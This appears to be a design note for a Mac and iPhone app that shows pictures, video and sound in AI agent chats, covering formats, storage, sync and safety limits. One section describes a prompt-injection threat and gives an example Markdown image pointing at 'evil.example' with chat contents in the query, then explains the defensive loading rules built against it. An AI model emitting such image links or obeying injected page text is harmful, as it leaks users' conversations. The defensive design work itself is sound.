# Pictures, videos and sounds in agent chats (2026-12-25)

Agents can show media in their answers. Before, an answer was text only and everything else an agent handed over was dropped.

## How media arrives

| From | How | Where it shows |
|---|---|---|
| Any agent's text | Markdown `![words](address)`: https, `data:`, a file's path (absolute, `~/`, `file:`, or from the chat's folder) | In the answer, under the text it stands in |
| ACP agents (Claude Code, Antigravity, OpenCode) | `image`, `audio`, `resource_link`, `resource` blocks in `agent_message_chunk` | In the answer |
| The same blocks in a tool call's `content` | | In the opened step; also in the answer when the step's title says it makes pictures, video or sound (`AgentPaneMediaDesk.makesMedia`) |
| Codex | `imageGeneration` items; `imageView`; `content` of `mcpToolCall`, `contentItems` of `dynamicToolCall` | In the answer; the rest in the step |

`AgentChatMedia` (AereAgentKit) reads the blocks. Bytes go to a file at once (`AgentPaneMediaDesk.keep`), so a chat never holds them in memory. In the answer's text they stand as `![words](<aere-media:HASH.png>)`.

Formats: png, jpeg, gif, webp, svg, heic, avif, tiff, bmp; mp4, mov, webm; mp3, m4a, wav, aiff, flac, ogg. The bytes decide what a file is, not its label. At most 8 for a step, 40 for an answer, 24 MB for a web picture, 32 MB for bytes an agent sends.

## What loads by itself

An answer is the agent's text, and the agent reads pages that may want something from it. A page can make it write `![](https://evil.example/p.png?q=WHAT-WE-TALKED-ABOUT)`: loading that picture sends the words away. So a web picture loads without a press only when asking for it tells nobody more than they could have learned already:

- The agent got a page of the same site with its own web tool (a completed `fetch` step whose input names the address), and this very address stood in a page it got. It can ask that site for anything already. What a shell printed, a script returned, a search listed, a file holds or one of Aere's tools said doesn't count: the agent can put anything there. A page of another site doesn't count either: it could offer a thousand addresses to choose from. Claude Code's tool answers a question about the page instead of giving it, so there only the very host it asked counts. A redirect may lead to the same site or an open host.
- The person pressed this address, or another of the same host while this one waited in the chat too. One written later waits for its own press: the agent could put anything into it.
- The person let the agent read that site in Aere, or wrote the address themselves (outside projects: in a project other agents write messages too; and not in a chat opened again, where the agent's replay has the pages that went with a message in it).
- It is on a big public host where the picture's owner doesn't see who asks (`openHosts`, `isOpen`). Never add a host that fetches another address for you (camo, wsrv.nl, i0.wp.com) or that shows how often a picture was seen (Unsplash, Pexels, Imgur). A redirect may only lead to another open host.

A choice says something too, so a chat asks one site, or one open host, by itself for at most 8 pictures (Wikimedia 4: it publishes a count for each picture and day), and all sites it read for at most 32. A press starts the count of that site again. An address with a key or an action in it, or one of the pages no agent may open (`AgentHardBlocks`), is never asked for without a press on it, nor is a redirect to one. A picture whose site sends on to where it may not go by itself is asked for once; then it waits for a press, however many steps end.

With the agents' Strict mode on, only what the person let the agent read, or this very picture's press, counts. Any other picture is one line with the agent's name for it and, apart from that, the real host, whole. A video or sound says its host too before it is played, because a press asks there. The request itself is a link preview's (`LinkFetcher`): no cookies, no referrer, public addresses only, checked again at every redirect.

Files load by themselves only from the chat's folders, what Aere keeps for the chat, temporary folders, where the agents put pictures they make (`AgentPaneMediaPlaces.agentFolders`), or when a finished step of this chat worked with the file (its `paths`; a file only named in a tool's result doesn't count). A chat in the home folder, or right in Documents, Desktop, Downloads and the like, has no folder of its own: there a file waits for a press. Links are followed first. A file that is only in iCloud, or on another machine's drive, waits for a press as well. A file or drawing that took too long isn't tried again before a press: the first try may still hold its thread. Anything else isn't even looked at before the press, so naming a file in Documents brings up no question from macOS. A file that isn't there yet is looked for again when a step ends.

Video and sound on the web load nothing before they are played. WebKit then asks for them itself: Aere looks the host up first (never this Mac or its network), but doesn't see where a redirect leads.

A picture over 64 megapixels isn't opened, and one that moves stands still over 4. An SVG that draws itself again and again, or names anything outside itself, isn't opened (`AgentPaneVectorCheck`); neither is one with scripts or `foreignObject`.

A plan to approve shows its text as written, with no media.

## Kept

`<storage>/Chat Media/<the chat's key>/`: bytes from agents by their hash, web pictures by their address's hash. A chat opened again shows them without asking the web. The bytes are written off the main thread, in order (`writeAll`). A project's coordinator that gets another agent takes them along (`move`). They go when the chat, its thread or its project is deleted, after 90 days without a new one, and oldest first past 1 GB (`tidy`, once a launch).

## On screen

One picture stands alone, at most 520 by 400 points and never blown up. Several stand in rows of one height. A picture is looked for when it is within a screen and a half of what the person sees; its row settles (`unfolding`) and keeps the reader's place (`remeasure`). Only what isn't there (404, 410, no such file) and a broken file have their name struck out. What is there but can't be shown is a plain line: a press opens its address, or shows the file in the Finder. What couldn't be reached or took too long is tried again by a press. A click opens Quick Look (an SVG as a big picture on white, because Quick Look shows the file no larger than it says it is); the menu has Copy, Save As…, Open in New Tab, Show in Finder. A picture that moves plays while it is seen, and stands still with Reduce Motion.

A video or sound plays in its tile in WebKit's own player (`AgentPaneMediaPlayer`): a page without scripts that may load only media, with its own store. One plays at a time, and it stops when its row goes, is folded, or the pane closes. The wheel over it scrolls the chat.

## On the iPhone

Aere Agents shows the same pictures, videos and sounds in the same places, and those the person sent with a message. The Mac finds them, so its rules hold: a website is never asked by the phone for a picture, only by the Mac, and a press on either counts for both.

- **On the line** (`RemoteMedia.swift`): the chat's text and the names of a step's and a message's files travel as before. For each one about to be seen the phone sends `RemoteRequest.media` with its address and gets what it is, then its bytes in parts of 256 KB, so a video doesn't hold up what is said. `mediaChanged` says that something waiting may be there now. `RemoteProjects.showsMedia` tells the phone that this Mac gives them; without it the names show as before. A Mac without it in turn sees only a request it skips.
- **What the Mac gives** (`RemoteHostMedia`): only to a phone, only from a chat it looks at, and only what that chat itself names. A phone can't ask for a path. What Aere keeps travels by its name, a sent file by its id.
- **Small first:** the page gets a still picture of at most 1200 pixels, a jpeg, or a png where one can see through it. The file itself (at most 200 MB) comes when the person opens or plays it.
- **Sizes come with the chat** (`RemoteChat.sizes`), as far as the Mac knows them, so a row has its height before its picture. Where it isn't known, a place of a set height is kept and the picture fits into it. Heights never animate; only the picture fades in. A row above the reader that still gets another height doesn't move what they read (`ChatView.keepPlace`): it goes by a change of the height of a point or more, because iOS rounds the same height another way with every scroll. Asking only whether it changed took the scrolling for a change, and the page jumped without end.
- **A folder macOS asks about** (Documents, Desktop, another disk, iCloud): a file there that waits for a press says "Only on" that Mac. The press would bring up a question there with nobody to answer it (`AgentPaneMediaPlaces.needsItsMac`).
- **Video and sound:** a file comes over the line and plays in its place, in WebKit's player on a page without scripts (`PhoneMediaPage`). One on the web is played from there by the phone itself, after the press, as on the Mac: that site then sees the phone's address. The Mac checks the host first.
- **Memory:** a picture is unpacked only while it is within a screen of what the person sees, 40 MB of small ones are kept, and the last six whole files (`PhoneMedia`), in the temporary folder.
- **A press on a picture** opens it in iOS's Quick Look, with its zoom, Share and Save. The keyboard is put away first.

## From the iPhone

Photos and files go with a message, up to 10 of at most 50 MB each (`RemoteFile.swift`). The Mac says that it takes them (`RemoteProjects.takesFiles`); without that the phone doesn't offer it.

- **Picked** (`MessageFiles.swift`) from iOS's own photo picker, the camera or Files, so Aere Agents never gets to see the library. A photo becomes a JPEG of at most 3000 pixels, without the place it was taken: HEIC isn't read by every agent. Screenshots and pictures that move stay as they are up to 10 MB, and so do videos and whatever comes from Files. The photo picker's own Options leave a video's place out.
- **Kept on the phone** (`PhoneFiles`) from then on, in the app's own folder, each with a small picture: a message may wait for its Mac, or be changed and sent again. Copies no message needs go when the app starts.
- **On the line** each file goes in parts (`RemoteRequest.file`, 16 to 256 KB, as fast as the line is), one after the other, before its message. The Mac answers how much it has, so a line that drops goes on from there. Then the message names them by their ids (`files` of `.send` and `.newChat`). Messages of one chat stay in order: a short one written after a long video waits for it. Until the files are there, Edit takes the message back.
- **On the Mac** (`RemoteHostFiles`) they wait in a folder of that phone's, which nothing opens: at most 40 files or 600 MB, the oldest go first. It takes none while less than 2 GB of the disk would be left. Their message's chat takes copies of its own, and from there they are attachments like any other. A message whose files aren't all there is refused as a whole.
- **In the chat** the phone already has the small picture, so it stands there from the press on Send on, in the place it keeps, also while the message waits in line.
- A message without words says "Take a look at this file." (`RemoteWire.filesOnly`): agents need some.

## Agents know

One line in the instructions of Aere's MCP server for its own chats (`AgentMCPServer.chatShows`), and the description of the `aere-artifacts` skill (Antigravity sees only skill descriptions). Facts, no orders.

## Not yet

- A shop's picture waits for a press with Codex and Antigravity (tried 2026-12-25): Codex says neither which page its search opened nor what stood in it, so nothing shows that the agent read the picture's address there.
- A WebM has no first picture before it is played (macOS makes none).
- Another Mac's chat (Your Machines): the bytes don't travel there yet. It shows the name; a web picture opens as a link. The wire is the iPhone's, so only the asking side is missing.
- On the iPhone a video on the web that sends on to another address is asked for there by WebKit, as on the Mac.
- Media an agent writes as HTML (`<img>`, `<audio>`, `<video>`): it shows as text. OpenCode's free model did that for a sound and a video (2026-12-25), the others write Markdown.
- An answer from before a file was written again shows the old picture until the chat is opened again, then the new one: only the path is kept.
